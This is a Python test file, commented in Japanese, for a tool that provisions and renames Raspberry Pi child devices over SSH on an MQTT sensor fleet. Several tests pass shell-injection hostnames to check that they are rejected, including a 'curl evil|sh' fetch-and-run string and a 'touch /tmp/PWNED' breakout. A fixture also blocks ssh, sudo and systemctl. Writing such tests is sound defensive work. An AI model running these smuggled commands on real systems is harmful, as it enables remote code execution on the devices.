"""登録6工程の検証。

工程1(送信停止)を最初に置くのは、SDクローンだと MQTT の client_id が衝突して
2台が互いを蹴り合うため。この競合を止めるのが STA_NO の是正より先に来る。

対象は必ずIPで指定する。ホスト名で指定するとクローン2台のどちらを操作しているか
判別できない。
"""
import re

import pytest

from fleet_ui.provision import (
    add_to_inventory,
    adopt_keeping_identity,
    blank_sta_no,
    probe_hostname,
    register_host_key,
    register_new_child,
    rename_and_reboot,
    reset_plan_payload,
    stop_publisher,
    wait_for_return,
)
from scripts.tests.child_tree import FakeChildHost, make_child_tree


@pytest.fixture(autouse=True)
def _no_real_ssh(tmp_path, monkeypatch):
    """本物の ssh が走ったら即失敗。child_reset も tmp_path の外は拒否する。

    既定引数に束縛された run_cmd は関数の差し替えでは防げないので、subprocess.run 側で
    ネットワーク・特権系のコマンドだけ止める。"""
    import os
    import subprocess

    monkeypatch.setenv("CHILD_RESET_TEST_JAIL", str(tmp_path))
    real_run = subprocess.run
    blocked = {"ssh", "ssh-keyscan", "scp", "rsync", "sudo", "systemctl", "systemd-run"}

    def guarded(cmd, *a, **k):
        argv0 = os.path.basename(cmd[0]) if isinstance(cmd, list | tuple) and cmd else ""
        if argv0 in blocked:
            raise AssertionError(f"本物の {argv0} を呼ぼうとした")
        return real_run(cmd, *a, **k)

    monkeypatch.setattr(subprocess, "run", guarded)


def _recorder(fail_on=None, out=""):
    calls = []

    def run(cmd):
        calls.append(cmd)
        if fail_on and any(fail_on in c for c in cmd):
            raise RuntimeError("boom")
        return out
    run.calls = calls
    return run


_ALIGN_GW_RE = re.compile(r'python3 - "\$f" (\S+) <<')


def _align_readback(gw, *, host_now=None):
    env = "" if gw == "10.42.0.1" else f"MQTT_HOST={gw}"
    proc_host = "" if gw == "10.42.0.1" else gw
    return (
        "PID_BEFORE=100\nPID_NOW=200\nPROC_ENV=ok\n"
        f"PROC_MQTT_HOST={proc_host}\n"
        f"HOST_NOW={host_now or gw}\nENV_NOW={env}\nACTIVE_NOW=active\nJOIN_PROFILE=ok\n"
    )


def _is_align(cmd):
    return "send_target_config.json" in cmd[-1]


def _align_gw(cmd):
    m = _ALIGN_GW_RE.search(cmd[-1])
    return m.group(1) if m else "?"


def _hub_repo(tmp_path, gw_line=None):
    repo = tmp_path / "hub"
    repo.mkdir()
    if gw_line is not None:
        (repo / "site.env").write_text(gw_line + "\n", encoding="utf-8")
    return repo


def test_register_new_child_ssh_uses_accept_new():
    r = _recorder()
    stop_publisher("10.42.0.194", runner=r)
    joined = " ".join(" ".join(c) for c in r.calls)
    assert "StrictHostKeyChecking=accept-new" in joined
    r = _recorder()
    assert stop_publisher("10.42.0.194", runner=r).ok
    joined = " ".join(" ".join(c) for c in r.calls)
    assert "pi@10.42.0.194" in joined
    assert "stop child-csv-to-mqtt" in joined


def test_blank_sta_no_backs_up_first():
    r = _recorder()
    assert blank_sta_no("10.42.0.194", runner=r).ok
    joined = " ".join(" ".join(c) for c in r.calls)
    assert "clone-backup" in joined


def test_rename_updates_hostname_and_hosts_then_reboots():
    r = _recorder()
    assert rename_and_reboot("10.42.0.194", "pizero2w-3", runner=r).ok
    joined = " ".join(" ".join(c) for c in r.calls)
    assert "set-hostname pizero2w-3" in joined
    assert "/etc/hosts" in joined
    assert "reboot" in joined


def test_rename_does_not_substitute_by_the_old_hostname():
    """旧ホスト名で置換してはいけない。

    `\\b` はハイフンの手前でも単語境界になるため、旧名 pizero2w の置換が
    pizero2w-2 の行にも当たり pizero2w-3-2 のように別ホストの行を壊す。
    127.0.1.1 行を丸ごと差し替える形にすれば旧名に依存せず、set-hostname との
    順序も問題にならない。
    """
    r = _recorder()
    rename_and_reboot("10.42.0.194", "pizero2w-3", runner=r)
    cmd = r.calls[0][-1]
    assert "$(hostname)" not in cmd
    assert "127.0.1.1" in cmd


def test_rename_appends_the_hosts_line_when_missing():
    """127.0.1.1 行が無い機体でも名前解決が壊れたままにならないこと。"""
    r = _recorder()
    rename_and_reboot("10.42.0.194", "pizero2w-3", runner=r)
    cmd = r.calls[0][-1]
    assert "tee -a /etc/hosts" in cmd


def test_failed_step_returns_not_ok_instead_of_raising():
    r = _recorder(fail_on="child-csv-to-mqtt")
    res = stop_publisher("10.42.0.194", runner=r)
    assert res.ok is False
    assert res.message


def test_wait_for_return_finds_the_device_by_mac_after_reboot():
    """再起動でIPが変わり得るのでMACで引き直す。"""
    seen = {"n": 0}

    def runner(cmd):
        seen["n"] += 1
        if seen["n"] < 3:
            return ""          # まだ戻っていない
        return "10.42.0.77 lladdr 88:a2:9e:30:5e:46 REACHABLE\n"

    res = wait_for_return("88:a2:9e:30:5e:46", timeout_s=30,
                          runner=runner, sleeper=lambda s: None)
    assert res.ok
    assert "10.42.0.77" in res.message


def test_wait_for_return_times_out_cleanly():
    res = wait_for_return("88:a2:9e:30:5e:46", timeout_s=4,
                          runner=lambda cmd: "", sleeper=lambda s: None)
    assert res.ok is False


def test_wait_for_return_uses_ap_dev_env(monkeypatch):
    monkeypatch.setenv("AP_DEV", "wlan0")
    seen = []

    def runner(cmd):
        seen.append(cmd)
        return "10.42.0.77 lladdr 88:a2:9e:30:5e:46 REACHABLE\n"

    res = wait_for_return(
        "88:a2:9e:30:5e:46",
        timeout_s=30,
        runner=runner,
        sleeper=lambda s: None,
    )
    assert res.ok
    assert seen[0] == ["ip", "-4", "neigh", "show", "dev", "wlan0"]


def test_register_host_key_appends_to_known_hosts(tmp_path):
    """本物の ~/.ssh/known_hosts を汚さないよう、必ず known_hosts を渡すこと。"""
    kh = tmp_path / "known_hosts"
    kh.write_text("", encoding="utf-8")
    r = _recorder(out="pizero2w-3.local ssh-ed25519 AAAA\n")
    assert register_host_key("pizero2w-3.local", runner=r, known_hosts=kh).ok
    assert any(c[0] == "ssh-keyscan" for c in r.calls)
    assert "pizero2w-3.local" in kh.read_text(encoding="utf-8")


def test_register_host_key_writes_nothing_when_keyscan_is_empty(tmp_path):
    """鍵が取れなかったのに空行を足すと known_hosts が汚れるだけ。"""
    kh = tmp_path / "known_hosts"
    kh.write_text("既存の行\n", encoding="utf-8")
    register_host_key("nowhere.local", runner=_recorder(out=""), known_hosts=kh)
    assert kh.read_text(encoding="utf-8") == "既存の行\n"


def test_add_to_inventory_appends_the_entry(tmp_path):
    f = tmp_path / "children.conf"
    f.write_text("# 見出し\nzero2\n", encoding="utf-8")
    assert add_to_inventory("pizero2w-3.local", path=f).ok
    assert f.read_text(encoding="utf-8").splitlines()[-1] == "pizero2w-3.local"


def test_add_to_inventory_is_idempotent(tmp_path):
    """二重登録すると同じ子へ二重配布してしまう。"""
    f = tmp_path / "children.conf"
    f.write_text("zero2\npizero2w-3.local\n", encoding="utf-8")
    res = add_to_inventory("pizero2w-3.local", path=f)
    assert res.ok
    assert f.read_text(encoding="utf-8").count("pizero2w-3.local") == 1


def test_rename_refuses_shell_metacharacters():
    """new_hostname は sed / printf へ素で埋め込まれる。呼び出し側の検証に
    依存せず、この関数自身で弾くこと。

    `x/"; touch /tmp/PWNED; echo "` は sed の二重引用符から抜けて子の上で
    任意のコマンドを実行できてしまう。
    """
    r = _recorder()
    res = rename_and_reboot("10.42.0.194", 'x/"; touch /tmp/PWNED; echo "', runner=r)
    assert res.ok is False
    assert r.calls == []          # 一切実行しない


def test_rename_refuses_single_quote_injection():
    r = _recorder()
    assert rename_and_reboot("10.42.0.194", "a'; curl evil|sh; echo '", runner=r).ok is False
    assert r.calls == []


def test_rename_refuses_trailing_newline():
    """`$` は末尾改行の直前でもマッチするため、'pizero2w-3\\n' が通っていた。"""
    r = _recorder()
    assert rename_and_reboot("10.42.0.194", "pizero2w-3\n", runner=r).ok is False
    assert r.calls == []


def test_adopt_keeps_identity_and_skips_blank_rename(tmp_path):
    calls = []

    def run(cmd):
        calls.append(cmd)
        if cmd[-1] == "hostname":
            return "zero2\n"
        if "ssh-keyscan" in cmd:
            return "hostkey-line\n"
        if _is_align(cmd):
            return _align_readback(_align_gw(cmd))
        return ""

    inv = tmp_path / "children.conf"
    inv.write_text("# empty\n", encoding="utf-8")
    known = tmp_path / "known_hosts"
    known.write_text("", encoding="utf-8")
    res = adopt_keeping_identity(
        "10.42.0.9",
        existing=[],
        runner=run,
        known_hosts=known,
        inventory_path=inv,
        repo=_hub_repo(tmp_path),
    )
    assert res.ok, res.message
    joined = "\n".join(" ".join(c) for c in calls)
    assert "hostnamectl" not in joined
    assert "id_names_config" not in joined
    assert "zero2.local" in inv.read_text(encoding="utf-8")
    assert "hostkey-line" in known.read_text(encoding="utf-8")


def test_adopt_without_ssh_key_explains_sd_path():
    res = adopt_keeping_identity("10.42.0.9", existing=[], runner=lambda cmd: "")
    assert not res.ok
    assert "子SD" in res.message or "SSH" in res.message


def test_probe_hostname_rejects_injection_without_running_ssh():
    calls = []
    host = probe_hostname("10.42.0.1; rm", runner=lambda cmd: calls.append(cmd) or "nope")
    assert host == ""
    assert calls == []


def test_register_new_child_blanks_sta_and_renames(tmp_path):
    from fleet_ui.provision import StepResult

    calls = []
    child = FakeChildHost()

    def run(cmd, input_text=None):
        calls.append(cmd)
        reply = child.handle_cmd(cmd, input_text)
        if reply is not None:
            return reply
        if "ssh-keyscan" in cmd:
            return "hostkey-line\n"
        if _is_align(cmd):
            return _align_readback(_align_gw(cmd))
        return ""

    inv = tmp_path / "children.conf"
    inv.write_text("# empty\n", encoding="utf-8")
    known = tmp_path / "known_hosts"
    known.write_text("", encoding="utf-8")
    res = register_new_child(
        "10.42.0.194",
        "aa:bb:cc:dd:ee:ff",
        "pizero2w-3",
        existing=["zero2.local"],
        runner=run,
        wait_fn=lambda mac, **k: StepResult(ok=True, message="復帰", output="10.42.0.80"),
        known_hosts=known,
        inventory_path=inv,
        repo=_hub_repo(tmp_path),
    )
    assert res.ok, res.message
    joined = "\n".join(" ".join(c) for c in calls)
    assert "stop child-csv-to-mqtt" in joined
    assert "clone-backup" in joined
    assert "set-hostname pizero2w-3" in joined
    assert "avahi-daemon" in joined
    assert "pi@zero2.local" in joined
    assert "pi@10.42.0.80" in joined
    assert "pizero2w-3.local" in inv.read_text(encoding="utf-8")
    assert "局番号は空" in res.message


def test_register_new_child_rejects_duplicate_hostname(tmp_path):
    from fleet_ui.provision import StepResult
    res = register_new_child(
        "10.42.0.194",
        "aa:bb:cc:dd:ee:ff",
        "zero2",
        existing=["zero2.local"],
        runner=lambda cmd: "",
        wait_fn=lambda mac, **k: StepResult(ok=True, message=""),
        inventory_path=tmp_path / "children.conf",
    )
    assert not res.ok
    assert "既に使われています" in res.message


def test_wait_for_return_rejects_the_stale_entry_left_by_the_reboot():
    """再起動直後もARPには古い記録が残る。在ることを復帰と見なしてはいけない。

    2026-09-23 の実機検証で踏んだ。工程3で再起動をかけた直後、まだ落ちて
    いない子のARP記録を「復帰」と判定し、工程4(mDNS)と工程5(host key)が
    起動前の相手に対して空振りした。それでも「登録しました」と表示された。
    """
    neigh = "10.42.0.51 lladdr 88:a2:9e:85:8e:4b STALE\n"
    probes = []

    def runner(cmd):
        return neigh

    def prober(ip):
        # 再起動中は応答しない。3回目で起き上がる。
        probes.append(ip)
        return len(probes) >= 3

    res = wait_for_return(
        "88:a2:9e:85:8e:4b", timeout_s=60,
        runner=runner, sleeper=lambda s: None, prober=prober,
    )
    assert res.ok, res.message
    assert len(probes) >= 3, "応答を確かめずに復帰と判定している"
    assert res.output == "10.42.0.51"


def test_wait_for_return_fails_when_the_child_never_answers():
    """ARPに残り続けても、応答しないなら復帰していない。"""
    def runner(cmd):
        return "10.42.0.51 lladdr 88:a2:9e:85:8e:4b STALE\n"

    res = wait_for_return(
        "88:a2:9e:85:8e:4b", timeout_s=20,
        runner=runner, sleeper=lambda s: None, prober=lambda ip: False,
    )
    assert not res.ok
    assert "復帰" in res.message


# --- B2-T11: 付け替え先ハブの AP_GW_IP へ送り先を揃える ---------------------------------


def _adopt_runner(align=None, child=None):
    calls = []
    child = child or FakeChildHost()

    def run(cmd, input_text=None):
        calls.append(cmd)
        reply = child.handle_cmd(cmd, input_text)
        if reply is not None:
            return reply
        if cmd[-1] == "hostname":
            return "zero2\n"
        if "ssh-keyscan" in cmd:
            return "hostkey-line\n"
        if _is_align(cmd):
            gw = _align_gw(cmd)
            return align(gw) if align else _align_readback(gw)
        return ""

    run.calls = calls
    run.child = child
    return run


def _adopt(tmp_path, run, gw_line=None, ip="10.42.1.9"):
    inv = tmp_path / "children.conf"
    inv.write_text("# empty\n", encoding="utf-8")
    known = tmp_path / "known_hosts"
    known.write_text("", encoding="utf-8")
    res = adopt_keeping_identity(
        ip,
        existing=[],
        runner=run,
        known_hosts=known,
        inventory_path=inv,
        repo=_hub_repo(tmp_path, gw_line),
    )
    return res, inv


def test_adopt_aligns_send_target_to_hub_gw_after_inventory(tmp_path):
    run = _adopt_runner()
    res, inv = _adopt(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert res.ok, res.message
    aligns = [c for c in run.calls if _is_align(c)]
    assert len(aligns) == 1
    assert "pi@10.42.1.9" in aligns[0]
    assert _align_gw(aligns[0]) == "10.42.1.1"
    assert "MQTT_HOST" in aligns[0][-1]
    assert "zero2.local" in inv.read_text(encoding="utf-8")


def test_adopt_aligns_to_default_when_hub_uses_default(tmp_path):
    run = _adopt_runner()
    res, _inv = _adopt(tmp_path, run, ip="10.42.0.9")
    assert res.ok, res.message
    (align_cmd,) = [c for c in run.calls if _is_align(c)]
    assert _align_gw(align_cmd) == "10.42.0.1"
    assert "rm -f" in align_cmd[-1]  # 既定へ戻す向きも同じ処理


def test_adopt_reports_failure_when_align_readback_disagrees(tmp_path):
    run = _adopt_runner(align=lambda gw: _align_readback(gw, host_now="10.42.0.1"))
    res, inv = _adopt(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert not res.ok
    assert "記録が届きません" in res.message
    assert "python3 -m fleet_ui.child_cli align zero2.local" in res.message
    assert "zero2.local" in inv.read_text(encoding="utf-8")  # 取り込み自体は済んでいる


def test_adopt_rejects_bad_site_env_gw_before_touching_ssh(tmp_path):
    run = _adopt_runner()
    res, _inv = _adopt(tmp_path, run, gw_line="AP_GW_IP=nonsense")
    assert not res.ok
    assert "AP_GW_IP" in res.message
    assert run.calls == []


def _register(tmp_path, run, gw_line=None):
    from fleet_ui.provision import StepResult

    inv = tmp_path / "children.conf"
    inv.write_text("# empty\n", encoding="utf-8")
    known = tmp_path / "known_hosts"
    known.write_text("", encoding="utf-8")
    res = register_new_child(
        "10.42.1.194",
        "aa:bb:cc:dd:ee:ff",
        "pizero2w-3",
        existing=["zero2.local"],
        runner=run,
        wait_fn=lambda mac, **k: StepResult(ok=True, message="復帰", output="10.42.1.80"),
        known_hosts=known,
        inventory_path=inv,
        repo=_hub_repo(tmp_path, gw_line),
    )
    return res, inv


def test_register_new_child_aligns_after_reboot_and_inventory(tmp_path):
    run = _adopt_runner()
    res, inv = _register(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert res.ok, res.message
    aligns = [i for i, c in enumerate(run.calls) if _is_align(c)]
    assert len(aligns) == 1
    cmd = run.calls[aligns[0]]
    assert "pi@10.42.1.80" in cmd  # 再起動後の新しい IP(古い IP ではない)
    assert _align_gw(cmd) == "10.42.1.1"
    reboot = [i for i, c in enumerate(run.calls) if "sudo reboot" in c[-1]]
    assert reboot
    assert aligns[0] > max(reboot)
    assert "pizero2w-3.local" in inv.read_text(encoding="utf-8")
    assert "局番号は空" in res.message


def test_register_new_child_reports_failure_when_align_fails(tmp_path):
    run = _adopt_runner(align=lambda gw: "")
    res, inv = _register(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert not res.ok
    assert "記録が届きません" in res.message
    assert "python3 -m fleet_ui.child_cli align pizero2w-3.local" in res.message
    assert "pizero2w-3.local" in inv.read_text(encoding="utf-8")


def test_register_new_child_rejects_bad_site_env_gw_before_stopping_anything(tmp_path):
    run = _adopt_runner()
    res, _inv = _register(tmp_path, run, gw_line="AP_GW_IP=1.2.3")
    assert not res.ok
    assert "AP_GW_IP" in res.message
    assert run.calls == []


# --- クローン増設: 改名の前に、持ち越した未送信の記録を空にする -------------------------------


def _reset_kind(cmd):
    inner = cmd[-1]
    for needle, name in (
        ("python3 - plan", "plan"),
        ("python3 - apply", "apply"),
        ("python3 - verify", "verify"),
        ("systemctl stop picamera", "stop"),
        ("systemctl start picamera", "start"),
        ("stop child-csv-to-mqtt", "stop_publisher"),
        ("clone-backup", "blank"),
        ("set-hostname", "rename"),
    ):
        if needle in inner:
            return name
    return "other"


def test_register_new_child_resets_before_rename(tmp_path):
    root = make_child_tree(tmp_path)
    run = _adopt_runner(child=FakeChildHost(root))
    res, _inv = _register(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert res.ok, res.message
    kinds = [k for k in (_reset_kind(c) for c in run.calls)
             if k in ("stop_publisher", "plan", "stop", "apply", "verify", "blank", "rename")]
    assert kinds == ["stop_publisher", "plan", "stop", "apply", "verify", "blank", "rename"]
    # 疑似の子は実際に空になり、実測の件数が結果に出る
    assert not (root / "home" / "pi" / "outbox" / "a.csv").exists()
    assert not list((root / "home" / "pi").glob("ack.db*"))
    assert "未送信の記録を消しました" in res.message
    assert "3 行" in res.message
    assert "局番号は空" in res.message


def test_register_new_child_does_not_rename_when_verify_finds_leftovers(tmp_path):
    root = make_child_tree(tmp_path)
    child = FakeChildHost(root, regrow=True)
    run = _adopt_runner(child=child)
    res, inv = _register(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert not res.ok
    kinds = [_reset_kind(c) for c in run.calls]
    assert "rename" not in kinds
    assert "blank" not in kinds
    assert not any("sudo reboot" in c[-1] for c in run.calls)
    assert "改名はしていません" in res.message
    assert "pizero2w-3.local" not in inv.read_text(encoding="utf-8")


def test_register_new_child_does_not_apply_when_stop_is_not_confirmed(tmp_path):
    root = make_child_tree(tmp_path)
    run = _adopt_runner(child=FakeChildHost(root, stop_fails=True))
    res, _inv = _register(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert not res.ok
    kinds = [_reset_kind(c) for c in run.calls]
    assert "apply" not in kinds
    assert "rename" not in kinds
    assert (root / "home" / "pi" / "outbox" / "a.csv").exists()


def test_register_new_child_stdin_is_the_script_and_runner_must_accept_it(tmp_path):
    """標準入力を受けられない runner では、黙って落とさず失敗(改名しない)。"""
    from fleet_ui import child_reset_remote

    root = make_child_tree(tmp_path)
    child = FakeChildHost(root)
    run = _adopt_runner(child=child)
    res, _inv = _register(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert res.ok
    assert child.stdin_seen == [child_reset_remote.load_script()] * 3
    calls = []

    def no_stdin(cmd):  # input_text を受けない
        calls.append(cmd)
        return ""

    (tmp_path / "second").mkdir()
    res, _inv = _register(tmp_path / "second", no_stdin)
    assert not res.ok
    assert not any("set-hostname" in c[-1] for c in calls)


# --- 取り込み: 消さずに件数だけ見せる -----------------------------------------------------


def test_adopt_never_erases_and_shows_the_count(tmp_path):
    root = make_child_tree(tmp_path)
    before = sorted(str(p) for p in root.rglob("*"))
    run = _adopt_runner(child=FakeChildHost(root))
    res, _inv = _adopt(tmp_path, run, gw_line="AP_GW_IP=10.42.1.1")
    assert res.ok, res.message
    kinds = [_reset_kind(c) for c in run.calls]
    assert "plan" in kinds
    assert not {"stop", "apply", "verify", "start"} & set(kinds)  # 止めない・消さない
    assert "消していません" in res.message
    assert "3 行" in res.message
    assert sorted(str(p) for p in root.rglob("*")) == before
    assert (root / "home" / "pi" / "outbox" / "a.csv").exists()


def test_adopt_succeeds_even_when_count_is_unavailable(tmp_path):
    run = _adopt_runner(child=FakeChildHost(truncate=("plan",)))
    res, _inv = _adopt(tmp_path, run)
    assert res.ok, res.message
    assert "件数は確認できません" in res.message


def test_reset_plan_payload_direct_changes_nothing(tmp_path):
    root = make_child_tree(tmp_path)
    run = _adopt_runner(child=FakeChildHost(root))
    payload = reset_plan_payload("10.42.1.9", runner=run)
    assert payload["ok"]
    assert payload["total"] > 0
    assert payload["plan"]["OUTBOX_LINES"] == "3"
    assert [_reset_kind(c) for c in run.calls] == ["plan"]
    bad = reset_plan_payload("10.42.1.9; rm", runner=run)
    assert not bad["ok"]
    assert bad["total"] is None
    assert len(run.calls) == 1  # 不正な IP では ssh しない
